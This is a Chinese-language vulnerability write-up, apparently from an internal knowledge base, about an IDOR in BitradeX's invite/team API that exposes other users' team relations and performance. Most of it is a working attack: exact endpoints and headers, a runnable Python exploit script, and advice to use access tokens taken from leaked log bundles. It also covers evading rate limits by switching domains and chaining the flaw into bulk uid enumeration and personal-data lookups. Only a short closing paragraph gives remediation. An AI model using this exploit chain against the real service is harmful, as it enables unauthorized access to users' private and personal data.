# BitradeX invite/team 服务按 query userId 读任意用户团队关系与业绩（IDOR）

## 原理

`/v1/invite/team/*` 与 `/v1/invite/public/invite/*` 这组读口把 query 参数 `userId`
直接作为「团队/邀请关系表」的查询主键回表，服务端只校验 `Authorization` 里的 token
是否有效（登录态），**完全不校验 userId 是否等于 token 属主**。

因此任何一个普通用户的 token 都是「万能读凭证」：把 `userId` 换成目标 uid，
返回的就是目标用户的团队数据。响应体里的 `data.userId` 会回显目标 uid，
是「数据随参数切换而非调用者」的最直接证据。

暴露面：他人邀请关系（上级/推荐人层级）、直属邀请人数、团队业绩（fixFund / demandFund /
totalPerformance / yesTotalPerformance）。**不含 SPOT 余额**——余额类接口的 userId 参数会被
服务端忽略（回调用者自己的余额），不要把它当成同一个漏洞。

## 前置条件（缺一不可）

1. 任意普通用户（accountLevel=1）未过期 accessToken；**无需管理员、无需目标本人 token**。
   - 来源参考：匿名可读对象存储日志包里的 accessToken（见 KB 条目 bitradex-invite-getuidsbypid-idor-full-uid-enum）。
   - 用前校验 JWT `exp`；过期返回 `{"code":401,"msg":"Token expire."}`。
2. 请求头：

```
token: <token>
Authorization: Bearer <同一 token>
check_agent: app_traffic
device: app
client-lang: en-US
User-Agent: okhttp/4.9.0     # 或 iPhone Safari UA
```

**不要带** `user-id` / `account-id` 头（网关直接 499 Illegal request，与身份无关）。
3. 直连，不走本机代理：`urllib.request.ProxyHandler({})` 或 `curl --noproxy '*'`；
   出口 IP 需落在允许地区。速率 ~1 req/s。

## 有效端点与差分判据（2026-11-13 实测，同一条 6856****806 token）

| 端点 | ?userId=6856****806（调用者） | ?userId=8438****505（目标） | 证明 |
|---|---|---|---|
| GET /v1/invite/public/invite/direct/count | `{"code":0,"data":8}` | `{"code":0,"data":0}` | 直属人数随参数切换 |
| GET /v1/invite/team/team/detail | data.userId=6856****806，fixFund/demandFund/totalPerformance 齐全 | data.userId=**8438****505**，同结构 | 团队业绩详情按参数回表 |
| GET /v1/invite/team/team/info | 回显 userId=6856****806 | 回显 userId=**8438****505** | 团队概要按参数回表 |
| GET /v1/invite/team/person/performance | data.userId=6856****806 | data.userId=**8438****505** | 个人业绩按参数回表 |
| GET /v1/invite/team/member/relation | `{"level":2}` | `{"level":0}` | 上级/推荐层级随参数切换 |
| 同路径去掉 token + Authorization | — | `{"code":401,"msg":"Token expire."}` | 鉴权边界仅为登录态 |

原始响应样例（probe4.json）：

```json
{"code":0,"info":"success","msgInfo":[],"data":{"userId":84382972505,"fixFund":0,"demandFund":0,"totalPerformance":0,"yesTotalPerformance":0,"yesTodayPerformance":0},"ts":1794547761785}
{"code":0,"msg":"success","msgInfo":[],"data":0,"ts":1794547789049}
{"code":0,"info":"success","msgInfo":[],"data":{"userId":84382972505,"referralType":null,"level":0},"ts":1794547791549}
```

### 需非零目标才能定性的端点（本次目标全 0，只做了可达性）

- `/v1/invite/public/user-team/profit/yes/profit?userId=` → 团队昨日/累计收益（本次两侧全 0）
- `/v1/invite/team/yes/contribute/info?userId=` → 昨日贡献收益（两侧全 0）
- `/v1/invite/public/team/getOrderAmountByTypeAndUserId?userId=` → 本次 data:null，猜测还需 `type`/`productType`
- `/v1/invite/public/team/getDemandOrderListByUserId?userId=` → 本次 data:null
- `/v1/invite/openapi/invite/commission?uid=` → 本次 data:null

这些端点**不带属主校验的迹象一致**，但只有拿到业绩/订单非零的 uid 才能作为差分证据，
报告里别把全 0 的响应写成「已读出他人业绩」。

## 复现脚本

```python
#!/usr/bin/env python3
# 用法: python bitradex_invite_team_userid_idor.py <目标uid> [--base https://app.bitradex.mobi]
import json, sys, time, urllib.request, urllib.error

BASE  = "https://app.bitradex.mobi"   # app.bitradex.ai / www.bitradex.ai 同后端
TOKEN = "<REDACTED>"                  # 任意普通用户(accountLevel=1)未过期 accessToken
SELF  = "<调用者自己的uid>"            # 基线用，从 token 对应账号拿
TARGET = sys.argv[1]

opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 关键：不吃本机代理

def call(path, anon=False):
    req = urllib.request.Request(BASE + path, method="GET")
    if not anon:
        req.add_header("token", TOKEN)
        req.add_header("Authorization", "Bearer " + TOKEN)
    req.add_header("check_agent", "app_traffic")
    req.add_header("device", "app")
    req.add_header("client-lang", "en-US")
    req.add_header("User-Agent", "okhttp/4.9.0")
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

PATHS = [
    "/v1/invite/public/invite/direct/count?userId={u}",
    "/v1/invite/team/team/info?userId={u}",
    "/v1/invite/team/team/detail?userId={u}",
    "/v1/invite/team/person/performance?userId={u}",
    "/v1/invite/team/member/relation?userId={u}",
]

report = {}
for t in PATHS:
    row = {}
    for tag, u in (("self", SELF), ("target", TARGET)):
        st, body = call(t.format(u=u))
        row[tag] = {"status": st, "body": body[:900]}
        print(f"[{tag} {st}] {t.format(u=u)}\n    {body[:300]}")
        time.sleep(1.0)
    report[t] = row

# 鉴权边界：同一路径匿名
st, body = call(PATHS[0].format(u=TARGET), anon=True)
print(f"[anon {st}] {body[:200]}")   # 期待 {\"code\":401,\"msg\":\"Token expire.\"}
report["anon"] = {"status": st, "body": body[:300]}

json.dump(report, open(f"bitradex_team_idor_{TARGET}.json", "w", encoding="utf-8"),
          ensure_ascii=False, indent=1)
```

## 判据（三态，缺一不能定性）

1. **差分**：同一条 token，`userId=self` 与 `userId=target` 返回不同数值/回显不同 userId。
   典型：direct/count 8 → 0；member/relation level 2 → 0；team/detail 的 data.userId 跟着变。
2. **非静态**：换一个不存在的 uid，应返回全 0 / 空结构，而不是照抄上一发的结果
   （排除网关缓存或默认值）。
3. **鉴权边界**：去掉 token/Authorization → `{"code":401,"msg":"Token expire."}`
   （部分域名/旧版本可能 403）。确认只是「需登录」，不是完全匿名。

## 失败/误判常见原因

1. **走本机代理** → 回包被改写或 403/456。`ProxyHandler({})` / `curl --noproxy '*'`。
2. **带 `user-id` 或 `account-id` 头** → 网关恒 499 Illegal request（连自己的 uid 也 499），
   会被误读成「有属主校验」，其实是头被禁。
3. **把 spot/balance 类接口当同一漏洞**：`/v1/spot/balance/balances?userId=`、
   `/v1/risk/private/withdraw/riskReason?userId=` 的 userId 参数被**服务端忽略**，恒回调用者自己的数据。
   只有 invite/team 这组读口会真的切换数据。
4. **目标恰好业绩全 0**：无法从数值上差分时，用 `data.userId` 回显（team/info、team/detail、
   person/performance、member/relation）作为判据；不要拿全 0 的 profit 接口下结论。
5. **token 过期/被吊销**：`code:401 Token expire.`；日志包里取的 token 必须先验 `exp`。
6. **高频**：app.bitradex.ai 侧约 11 发即 CF 456；批量补数据改走 app.bitradex.mobi，1 req/s 足够。

## 联动链

```
任意普通用户 token
  ├─ /v1/invite/team/team/detail?userId=<uid>      → 目标团队业绩
  ├─ /v1/invite/team/member/relation?userId=<uid>  → 目标上级/层级（定位团队长）
  ├─ /v1/invite/public/invite/direct/count?userId= → 目标直属人数
  └─ /v1/invite/public/invite/getUidsByPid?pid=<uid> → 该团队长伞下全部 uid（KB 条 632）
                                                      └→ /v1/user/detail?id= / /v1/user/auth?id=（PII）

反向利用：先用 member/relation 沿 level 上溯找团队根，再 getUidsByPid 一次拉整个团队 uid 字典。
```

## 修复建议

读口不要接受 query `userId` 作为身份来源：从 token 解析 uid，或对传入 userId 做
「本人 / 直属上级 / 管理员」三类关系的服务端校验；至少禁止非本人查询他人业绩与上级关系。